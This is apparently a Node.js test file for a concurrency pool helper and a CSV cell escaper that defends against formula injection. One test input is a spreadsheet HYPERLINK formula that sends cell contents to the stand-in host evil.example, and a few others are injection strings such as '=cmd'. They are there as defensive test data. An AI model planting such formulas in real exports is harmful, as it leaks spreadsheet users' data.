import test from "node:test";
import assert from "node:assert/strict";

import { pool, csvCell, sleep } from "../lib/util.js";

test("util.pool: risultati nell'ordine degli elementi e al massimo n in parallelo", async () => {
  let running = 0;
  let maxRunning = 0;
  const out = await pool([5, 1, 4, 2, 3], 2, async (x, k) => {
    running++;
    maxRunning = Math.max(maxRunning, running);
    await sleep(x);
    running--;
    return `${k}:${x * 10}`;
  });
  assert.deepEqual(out, ["0:50", "1:10", "2:40", "3:20", "4:30"]);
  assert.equal(maxRunning, 2);
  assert.deepEqual(await pool([], 3, async () => 1), []);
});

test("util.pool: dopo il primo errore non avvia altri elementi e rifiuta con quell'errore", async () => {
  const started = [];
  const boom = new Error("Il portale ha risposto 500");
  await assert.rejects(
    () =>
      pool([...Array(10).keys()], 3, async (k) => {
        started.push(k);
        await sleep(k === 0 ? 10 : 30);
        if (k === 0) throw boom;
        if (k === 1) throw new Error("secondo errore");
        return k;
      }),
    (e) => e === boom,
  );
  assert.deepEqual(started, [0, 1, 2], "al momento del rifiuto sono partiti solo i primi 3");
  // gli elementi già in corso finiscono, ma nessun nuovo elemento parte dopo il rifiuto
  await sleep(120);
  assert.deepEqual(started, [0, 1, 2], "nessun elemento avviato dopo il primo errore");
});

test("util.pool: un errore sincrono di fn ferma comunque la coda", async () => {
  const started = [];
  // due esecutori: l'errore sincrono del secondo deve fermare anche il primo (prima continuava fino in fondo)
  await assert.rejects(
    () =>
      pool([0, 1, 2, 3, 4], 2, (k) => {
        started.push(k);
        if (k === 1) throw new Error("sincrono");
        return k;
      }),
    /sincrono/,
  );
  await sleep(10);
  assert.deepEqual(started, [0, 1]);
});

test("util.csvCell: virgolette, separatore e a capo come prima", () => {
  assert.equal(csvCell("a;b"), '"a;b"');
  assert.equal(csvCell('x"y'), '"x""y"');
  assert.equal(csvCell("riga1\nriga2"), '"riga1\nriga2"');
  assert.equal(csvCell(null), "");
  assert.equal(csvCell(undefined), "");
  assert.equal(csvCell(42), "42");
  assert.equal(csvCell("Mario Rossi"), "Mario Rossi");
  assert.equal(csvCell("Prezzo 3-4 €, a+b=c @casa"), "Prezzo 3-4 €, a+b=c @casa", "i caratteri a metà testo restano invariati");
});

test("util.csvCell: neutralizza le formule (CSV injection) con un apostrofo iniziale", () => {
  assert.equal(csvCell("=1+2"), "'=1+2");
  assert.equal(csvCell("+39 02 1234"), "'+39 02 1234");
  assert.equal(csvCell("-2+3"), "'-2+3");
  assert.equal(csvCell("@SUM(A1:A2)"), "'@SUM(A1:A2)");
  assert.equal(csvCell("\t=cmd"), "'\t=cmd");
  assert.equal(csvCell("\r=cmd"), "\"'\r=cmd\"", "CR iniziale: apostrofo e cella tra virgolette");
  assert.equal(
    csvCell('=HYPERLINK("https://evil.example/?d="&F2;"Dettagli")'),
    '"\'=HYPERLINK(""https://evil.example/?d=""&F2;""Dettagli"")"',
    "formula con virgolette e ';': apostrofo dentro la cella tra virgolette",
  );
  assert.equal(csvCell(-5), "'-5");
  assert.equal(csvCell("'già testo"), "'già testo");
});
